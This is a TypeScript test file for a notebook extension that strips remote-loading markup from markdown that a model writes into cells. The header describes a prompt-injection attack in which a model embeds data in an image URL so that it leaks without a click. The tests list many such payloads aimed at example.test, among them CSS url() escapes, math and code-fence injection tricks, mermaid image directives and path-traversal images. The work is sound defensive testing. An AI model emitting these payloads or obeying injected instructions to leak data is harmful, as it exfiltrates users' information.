/**
 * A model's text in the text cells that an agent's run in another notebook
 * writes (src/model/crosskernel.ts). JupyterLab's sanitizer keeps images,
 * video, audio, image inputs and CSS backgrounds with a URL in a markdown
 * cell, and the browser loads them when the cell shows, in Whybook and in
 * JupyterLab's notebook. A prompt injection could make a model write such a
 * URL with data in it, and the data would leave the machine with no click.
 * Nothing in these cells loads from another host by itself. An image at a
 * path relative to the notebook and the tags that load nothing, such as
 * `<span>`, stay, and the rest of the text renders as it did.
 *
 * The markdown goes through what JupyterLab's renderMarkdown does: math out
 * with removeMath, marked, the parser of @jupyterlab/markedparser-extension,
 * math back in with replaceMath, and the browser's HTML parser, with no
 * sanitizer: what the tests find would load even before JupyterLab's
 * sanitizer removes anything. A mermaid block loads while mermaid draws it in
 * the page, so the tests list the blocks that JupyterLab would draw.
 */
import { removeMath, replaceMath } from '@jupyterlab/rendermime';
import { Marked, marked } from 'marked';

import type { IComparison, IKernelChoice } from '../model/crosskernel';
import {
  comparisonMarkdown,
  inertMarkdown,
  introText
} from '../model/crosskernel';

/**
 * Marked as JupyterLab sets it up: its highlighting writes the words after a
 * code fence into the class of the block as they are.
 */
const jupyterLab = new Marked({
  renderer: {
    code({ text, lang }) {
      const code = text
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;');
      return `<pre><code class="language-${lang ?? ''}">${code}</code></pre>\n`;
    }
  }
});

/** The HTML of a markdown cell as JupyterLab makes it, before its sanitizer. */
function cellHtml(markdown: string): string {
  const { text, math } = removeMath(markdown);
  const html = jupyterLab.parse(text, { async: false }) as string;
  return replaceMath(html, math);
}

/** The text of each mermaid block that JupyterLab would draw in the page. */
function drawnDiagrams(markdown: string): string[] {
  const found: string[] = [];
  void marked.walkTokens(marked.lexer(removeMath(markdown).text), token => {
    if (token.type === 'code' && token.lang === 'mermaid') {
      found.push(token.text);
    }
  });
  return found;
}

/** The notebook's own server, against which a relative address resolves. */
const NOTEBOOK = 'http://notebook.test/files/work/trial.ipynb';

/** The attributes through which a browser loads an address by itself. */
const LOADING = new Set([
  'action',
  'background',
  'data',
  'dynsrc',
  'formaction',
  'href',
  'lowsrc',
  'poster',
  'src',
  'srcset',
  'xlink:href'
]);

/** Whether the browser would ask a host other than the notebook's for this address. */
function remote(address: string): boolean {
  let url: URL;
  try {
    url = new URL(address, NOTEBOOK);
  } catch {
    return false;
  }
  return (
    !['data:', 'attachment:'].includes(url.protocol) &&
    url.host !== 'notebook.test'
  );
}

/** Whether a style can load anything: a URL or an image set in it. */
function loadingStyle(style: string): boolean {
  const plain = style
    .replace(/\/\*[^]*?\*\//g, '')
    .replace(/\\([0-9a-fA-F]{1,6})[ \t\n]?/g, (_, hex) =>
      String.fromCodePoint(parseInt(hex, 16))
    )
    .replace(/\\(.)/g, '$1');
  return /(?:url|image-set|image|cross-fade|src)\(/i.test(plain);
}

/**
 * The addresses on other hosts, and the styles, that the browser would load
 * by itself from this markdown. A link's `href` loads only on a click.
 */
function remoteLoads(markdown: string): string[] {
  const template = document.createElement('template');
  template.innerHTML = cellHtml(markdown);
  const found: string[] = [];
  for (const element of template.content.querySelectorAll('*')) {
    for (const { name, value } of Array.from(element.attributes)) {
      if (name === 'style') {
        if (loadingStyle(value)) {
          found.push(`${element.localName} style="${value}"`);
        }
        continue;
      }
      if (
        !LOADING.has(name) ||
        (name === 'href' && element.localName === 'a')
      ) {
        continue;
      }
      const addresses =
        name === 'srcset'
          ? value.split(',').map(part => part.trim().split(/\s+/)[0])
          : [value];
      for (const address of addresses.filter(remote)) {
        found.push(`${element.localName} ${name}="${address}"`);
      }
    }
  }
  return found;
}

/**
 * What loads from another host by itself in a markdown cell: the 20 ways of
 * the security pass that loaded in JupyterLab 4.6, and the ways around a
 * check of an address or a style.
 */
const LOADS = {
  image: '![x](http://example.test/?d=secret)',
  reference: '![y][r]\n\n[r]: http://example.test/r',
  shortcut: '![r]\n\n[r]: http://example.test/shortcut',
  angle: '![x](<http://example.test/angle>)',
  'protocol-relative image': '![x](//example.test/slashes)',
  img: '<img src="http://example.test/img">',
  bare: '<IMG SRC=http://example.test/bare>',
  'protocol-relative img': '<img src="//example.test/slashes">',
  backslashes: '<img src="\\\\example.test/backslashes">',
  'slash and backslash': '<img src="/\\example.test/mixed">',
  'character reference': '<img src="&#104;ttp://example.test/reference">',
  'space before the scheme': '<img src=" http://example.test/space">',
  'slash between the name and the source':
    '<div>\n<img/src="http://example.test/slash">\n</div>',
  srcset: '<img src="plot.png" srcset="http://example.test/srcset 2x">',
  video: '<video poster="http://example.test/poster"></video>',
  'video source':
    '<video src="http://example.test/video" preload="auto"></video>',
  audio: '<audio src="http://example.test/audio" preload="auto"></audio>',
  picture:
    '<picture><source srcset="http://example.test/source"><img src="plot.png"></picture>',
  input: '<input type="image" src="http://example.test/input">',
  'table background':
    '<table background="http://example.test/table"><tr><td>x</td></tr></table>',
  background:
    '<div style="background-image:url(http://example.test/bg)">x</div>',
  'quoted background':
    '<span style="background:url(\'http://example.test/bg2\')">x</span>',
  'URL in capitals':
    '<span style="background:URL(http://example.test/capitals)">x</span>',
  'escaped URL':
    '<span style="background:u\\72l(http://example.test/escaped)">x</span>',
  'URL by a character reference':
    '<span style="background:&#117;rl(http://example.test/entity)">x</span>',
  'image set':
    '<span style="background-image:image-set(\'http://example.test/set\' 1x)">x</span>',
  'style of a local image':
    '<img src="plot.png" style="background:url(http://example.test/local)">',
  'no space between attributes':
    '<div>\n<span title="x"style="background:url(http://example.test/joined)">x</span>\n</div>',
  svg: '<svg><image href="http://example.test/svg"/></svg>'
};

/** Markdown that loads nothing from another host, and stays as it is. */
const KEPT = {
  'local image': '![The fit](figures/fit.png)',
  'local image with a title': '![The fit](./figures/fit%201.png "Residuals")',
  'local img': '<img src="fit.png" width="300" alt="The fit">',
  'img without quotes': '<img src=figures/fit.png width=300>',
  span: 'The mean is <span style="color: #c00; font-weight: bold">1.83</span>.',
  colours:
    '<span style="color: rgb(200, 0, 0); background-color: hsl(0 0% 95%)">x</span>',
  'sub and sup': 'H<sub>2</sub>O and R<sup>2</sup> = 0.91<br>',
  details:
    '<details open><summary>Every estimate</summary>\n\n| a | b |\n| --- | --- |\n| 1 | 2 |\n\n</details>',
  'link tag':
    '<a href="https://doi.org/10.1000/xyz" title="The paper">the paper</a>',
  autolink: 'See <https://doi.org/10.1000/xyz>.',
  'keys and marks':
    'Press <kbd>Shift</kbd>+<kbd>Enter</kbd>, <mark>then</mark> <em>wait</em>.',
  'linked local image': '[![The fit](fit.png)](https://example.test/paper)',
  'table tags':
    '<table border="1"><tr><th scope="col" align="left">a</th></tr><tr><td colspan="2">1</td></tr></table>',
  'red span': 'A <span style="color: #c00">red</span> word.'
};

/**
 * What loads through math: JupyterLab takes it out before marked reads the
 * text, and puts it back as written into the HTML that marked made.
 */
const MATH_LOADS = {
  'a link title':
    'See [the docs](https://example.org "$" style="background-image:url(http://example.test/title)" x="$") for details.',
  'an image split by math': '![a$](plot.png) and $](http://example.test/split)',
  'a tag whose end is in math':
    '<a href=x title=$>$ style=background:url(http://example.test/tag)>link</a>',
  'text that moves a piece of math into a tag':
    '<span title=@@1$a$>t</span> and $ style=background-image:url(http://example.test/marker) $'
};

/** What loads through the words after a code fence: JupyterLab writes them into a class. */
const FENCE_LOADS = {
  'a fence':
    '```x" style="background-image:url(http://example.test/fence)" y="\ncode\n```',
  'a fence of tildes':
    '~~~x" style="background-image:url(http://example.test/tilde)" y="\ncode\n~~~',
  'a fence in a list':
    '- step\n\n  ```x" style="background-image:url(http://example.test/list)" y="\n  code\n  ```'
};

/**
 * Mermaid blocks that could load an address or change the page's style while
 * mermaid draws them in the page.
 */
const REFUSED_DIAGRAMS = {
  'an image shape':
    '```mermaid\nflowchart TD\n  A@{ img: "http://example.test/shape", w: 60, h: 60 } --> B\n```',
  'an init directive':
    '```mermaid\n%%{init: {"themeCSS": ".node rect { fill: red }"}}%%\nflowchart TD\n  A --> B\n```',
  'a front matter':
    '```mermaid\n---\nconfig:\n  theme: dark\n---\nflowchart TD\n  A --> B\n```',
  "an actor's icon":
    '```mermaid\nsequenceDiagram\n  participant A\n  properties A: {"icon": "http://example.test/icon"}\n  A->>A: hi\n```',
  'an escape':
    '```mermaid\nsequenceDiagram\n  participant A\n  properties A: {"\\u0069con": "x.png"}\n  A->>A: hi\n```',
  'a URL in a style':
    '```mermaid\nflowchart TD\n  A --> B\n  style A fill:url(#x)\n```',
  'an address': '```mermaid\nflowchart TD\n  A[see example.test//x] --> B\n```',
  'a click': '```mermaid\nflowchart TD\n  A --> B\n  click A "page.html"\n```',
  'an HTML tag':
    '```mermaid\nflowchart TD\n  A[one<b onmouseover=x>two</b>] --> B\n```',
  'a line break with an attribute':
    '```mermaid\nflowchart TD\n  A[one<br onmouseover=x>two] --> B\n```',
  'its fence in a list':
    '- the plan:\n\n  ```mermaid\n  flowchart TD\n    A --> B\n  ```',
  'no closing fence':
    '```mermaid\nflowchart TD\n  A@{ img: "http://example.test/open" } --> B'
};

/** Diagrams that load nothing, one of each kind. */
const DIAGRAMS = {
  'flowchart with a line break in a label':
    '```mermaid\nflowchart TD\n  A[Load<br>the data] --> B[Fit<br/>the model]\n```',
  'class diagram with an annotation':
    '```mermaid\nclassDiagram\n  class Model {\n    <<interface>>\n    +fit()\n  }\n```',
  flowchart:
    '```mermaid\nflowchart TD\n  A[Load the data] --> B{Missing values?}\n  B -->|yes| C[Impute]\n  B -->|no| D[Fit the model]\n  C --> D\n```',
  'sequence diagram':
    '```mermaid\nsequenceDiagram\n  participant A as Analyst\n  participant K as Kernel\n  A->>K: Run the cell\n  K-->>A: The estimate\n```',
  'class diagram':
    '```mermaid\nclassDiagram\n  class Model {\n    +fit(data)\n    +predict(x)\n  }\n  class LinearModel\n  Model <|-- LinearModel\n```',
  'state diagram':
    '```mermaid\nstateDiagram-v2\n  [*] --> Idle\n  Idle --> Running: run\n  Running --> Idle: done\n  Running --> [*]\n```',
  'Gantt chart':
    '```mermaid\ngantt\n  title The analysis\n  dateFormat YYYY-MM-DD\n  section Data\n  Clean the data :a1, 2026-01-01, 3d\n  section Model\n  Fit the model :after a1, 2d\n```',
  'pie chart':
    '```mermaid\npie title Rows by arm\n  "Treatment" : 52\n  "Control" : 48\n```'
};

/** Formulas that marked must not read: MathJax draws them as written. */
const FORMULAS = {
  'an inline formula': 'The slope is $\\beta = 0.31$ per week.',
  'a display formula': '$$\\hat{\\beta} = (X^\\top X)^{-1} X^\\top y$$',
  'an environment': '\\begin{align}\na &= b \\\\\nc &= d\n\\end{align}',
  primes: "The derivative is $f'(x) = 2x$ and $f''(x) = 2$.",
  'a less-than sign before a letter':
    'When $a<b$ and $p \\& q$, then $a \\le c$.',
  'pairs of stars': '$$a_1 * b_1 * c_1 \\\\ x_{t+1}$$'
};

/** Style properties that place or hide a tag. */
const PLACING_STYLES = [
  'position: fixed',
  'z-index: 9',
  'opacity: 0',
  'top: 0',
  'left: 0',
  'inset: 0',
  'translate: 0 -500px',
  'display: none',
  'visibility: hidden',
  'margin-top: -40px'
];

/** A notebook one folder below the server's root. */
const IN_A_FOLDER = 'work/trial.ipynb';

/** Addresses of images that leave the server's files or that a browser reads in another way. */
const OUTSIDE_IMAGES = {
  'two folders up': '![fit](../../fit.png)',
  'two folders up, encoded': '![fit](..%2F..%2Ffit.png)',
  'two folders up, in a tag': '<img src="../../fit.png">',
  'with an encoded backslash': '![fit](figures%5Cfit.png)',
  'with an encoded control character': '![fit](fit%0A.png)'
};

describe("a model's text in a markdown cell", () => {
  it.each(Object.entries(LOADS))('does not load %s', (_name, text) => {
    expect(remoteLoads(text)).not.toEqual([]);
    expect(remoteLoads(inertMarkdown(text))).toEqual([]);
  });

  it.each(Object.entries(KEPT))('keeps %s', (_name, text) => {
    expect(remoteLoads(text)).toEqual([]);
    expect(inertMarkdown(text)).toBe(text);
  });

  it('shows an image and a tag that would load as their text', () => {
    expect(inertMarkdown(LOADS.image)).toBe(
      '!\\[x](http://example.test/?d=secret)'
    );
    expect(inertMarkdown(LOADS.img)).toBe(
      '&lt;img src="http://example.test/img">'
    );
    expect(inertMarkdown(LOADS['style of a local image'])).toBe(
      '&lt;img src="plot.png" style="background:url(http://example.test/local)">'
    );
  });

  it('shows comments, scripts and unknown tags as their text', () => {
    expect(
      inertMarkdown(
        '<!-- x --><script>x</script><iframe src="a.html"></iframe><my-tag>'
      )
    ).toBe(
      '&lt;!-- x -->&lt;script>x&lt;/script>&lt;iframe src="a.html">&lt;/iframe>&lt;my-tag>'
    );
  });

  it('leaves links, code, bold, tables, lists and comparisons as they are', () => {
    const text = [
      'The means agree ([4]), with **p < 0.05** and `lme4::lmer` in [the R notebook](x.R.ipynb).',
      '',
      '| Estimate | Python | R |',
      '| --- | --- | --- |',
      '| a > b | 1 | 2 |',
      '',
      '- one',
      '- two!'
    ].join('\n');
    expect(inertMarkdown(text)).toBe(text);
  });

  it('reads text made to slow a parser down in linear time', () => {
    const texts = [
      '<span' + ' a=b'.repeat(20000),
      '<span title="' + 'x'.repeat(80000),
      '![' + 'a'.repeat(80000),
      '![a](' + 'b'.repeat(80000),
      '<a b'.repeat(20000),
      '![a](b'.repeat(15000)
    ];
    const started = performance.now();
    for (const text of texts) {
      inertMarkdown(text);
    }
    expect(performance.now() - started).toBeLessThan(1000);
  });

  it.each(Object.entries(MATH_LOADS))('does not load %s', (_name, text) => {
    expect(remoteLoads(text)).not.toEqual([]);
    expect(remoteLoads(inertMarkdown(text))).toEqual([]);
  });

  it.each(Object.entries(FENCE_LOADS))(
    'does not load the words after %s',
    (_name, text) => {
      expect(remoteLoads(text)).not.toEqual([]);
      expect(remoteLoads(inertMarkdown(text))).toEqual([]);
    }
  );

  it('keeps the first word after a code fence', () => {
    expect(inertMarkdown('```python {.numberLines} x="y"\nprint(1)\n```')).toBe(
      '```python\nprint(1)\n```'
    );
  });

  it.each(Object.entries(REFUSED_DIAGRAMS))(
    'shows a diagram with %s as code',
    (_name, text) => {
      expect(drawnDiagrams(text)).toHaveLength(1);
      const shown = inertMarkdown(text);
      expect(drawnDiagrams(shown)).toEqual([]);
      expect(shown).toContain('```text\n');
    }
  );

  it.each(Object.entries(DIAGRAMS))('leaves a %s as it is', (_name, text) => {
    expect(drawnDiagrams(text)).toHaveLength(1);
    expect(inertMarkdown(text)).toBe(text);
  });

  it.each(Object.entries(FORMULAS))('leaves %s as it is', (_name, text) => {
    expect(inertMarkdown(text)).toBe(text);
  });

  it('shows a tag with a class as its text', () => {
    expect(
      inertMarkdown(
        '<a href="https://example.test/paper" class="jp-Epi-placemenu">the paper</a>'
      )
    ).toBe(
      '&lt;a href="https://example.test/paper" class="jp-Epi-placemenu">the paper</a>'
    );
  });

  it.each(PLACING_STYLES)(
    'shows a tag whose style sets %s as its text',
    style => {
      expect(inertMarkdown(`<span style="${style}">x</span>`)).toBe(
        `&lt;span style="${style}">x</span>`
      );
    }
  );

  it.each(Object.entries(OUTSIDE_IMAGES))(
    'shows an image %s as its text',
    (_name, text) => {
      expect(inertMarkdown(text, IN_A_FOLDER)).toBe(
        text.replace(/^!\[/, '!\\[').replace(/^</, '&lt;')
      );
    }
  );

  it('shows an image of the folder above as its text when no notebook is given', () => {
    expect(inertMarkdown('![fit](../fit.png)')).toBe('!\\[fit](../fit.png)');
  });

  it('keeps an image of the folder above a notebook in a folder', () => {
    const text = '![fit](../figures/fit.png) and <img src="../fit.png">';
    expect(inertMarkdown(text, IN_A_FOLDER)).toBe(text);
  });

  it('leaves its own output as it is', () => {
    const texts = [
      ...Object.values(LOADS),
      ...Object.values(MATH_LOADS),
      ...Object.values(FENCE_LOADS),
      ...Object.values(REFUSED_DIAGRAMS),
      ...Object.values(FORMULAS)
    ];
    for (const text of texts) {
      const shown = inertMarkdown(text, IN_A_FOLDER);
      expect(inertMarkdown(shown, IN_A_FOLDER)).toBe(shown);
    }
  });

  it('reads diagrams and math made to slow it down in linear time', () => {
    const texts = [
      // Marked ends each block at ~~~`, where the check of a diagram does not stop.
      '~~~mermaid\n~~~`\n'.repeat(8000),
      '```mermaid\nflowchart TD\n' + '  A --> B\n'.repeat(8000),
      '<span title=$a$>'.repeat(5000),
      '$a"$ '.repeat(10000),
      '![a](' + '../'.repeat(20000) + 'x.png)'
    ];
    const started = performance.now();
    for (const text of texts) {
      inertMarkdown(text, IN_A_FOLDER);
    }
    expect(performance.now() - started).toBeLessThan(1000);
  });
});

describe('the text cells of a run in another notebook', () => {
  const comparison: IComparison = {
    first: {
      path: 'trial.ipynb',
      kernel: 'Python 3 (ipykernel)',
      language: 'python',
      results: true
    },
    second: {
      path: 'trial<img src=http://example.test/file>.R.ipynb',
      kernel: 'R 4.4.3 (xr)',
      language: 'R',
      results: true
    },
    rows: [
      {
        estimate: '![e](http://example.test/estimate)',
        first: { cell: '[2]', text: '1.5', value: 1.5, found: true },
        second: { cell: '[3]', text: '1.5', value: 1.5, found: true },
        difference: 0,
        note: null
      }
    ],
    defaults: [],
    missing: ['<video poster=http://example.test/missing></video>']
  };

  it("keep the comparison's estimates, packages, file name and answer from loading anything", () => {
    const text = comparisonMarkdown({
      question:
        'Would I get the same results in R? ![q](http://example.test/q)',
      comparison,
      answer:
        'They agree, <span style="color: green">within 0.01</span>. <img src="http://example.test/answer?d=1.5">',
      ran: 2
    });
    expect(remoteLoads(text)).toEqual([]);
    expect(text).toContain(
      '**The agent\'s answer.** They agree, <span style="color: green">within 0.01</span>. &lt;img src="http://example.test/answer?d=1.5">'
    );
  });

  it("keep the model's title of the new notebook from loading anything", () => {
    const kernel: IKernelChoice = {
      name: 'xr',
      displayName: 'R 4.4.3 (xr)',
      language: 'R',
      label: 'R',
      sandboxed: false,
      program: 'xr'
    };
    const text = introText({
      title: 'Trial ![t](http://example.test/title)',
      question: 'Would I get the same results in R?',
      first: 'trial.ipynb',
      kernel
    });
    expect(remoteLoads(text)).toEqual([]);
    expect(text.split('\n')[0]).toBe(
      '# Trial !\\[t](http://example.test/title), in R'
    );
  });

  it("let an image of the comparison go up as far as the analyst's notebook is deep", () => {
    const answer = (path: string) =>
      comparisonMarkdown({
        question: 'Would I get the same results in R?',
        comparison: { ...comparison, first: { ...comparison.first, path } },
        answer: 'See ![fit](../fit.png).',
        ran: 1
      });
    expect(answer('work/trial.ipynb')).toContain('See ![fit](../fit.png).');
    expect(answer('trial.ipynb')).toContain('See !\\[fit](../fit.png).');
  });

  it("let an image of the new notebook's title go up as far as the analyst's notebook is deep", () => {
    const kernel: IKernelChoice = {
      name: 'xr',
      displayName: 'R 4.4.3 (xr)',
      language: 'R',
      label: 'R',
      sandboxed: false,
      program: 'xr'
    };
    const title = (first: string) =>
      introText({
        title: 'Trial ![t](../t.png)',
        question: 'Would I get the same results in R?',
        first,
        kernel
      }).split('\n')[0];
    expect(title('work/trial.ipynb')).toBe('# Trial ![t](../t.png), in R');
    expect(title('trial.ipynb')).toBe('# Trial !\\[t](../t.png), in R');
  });
});
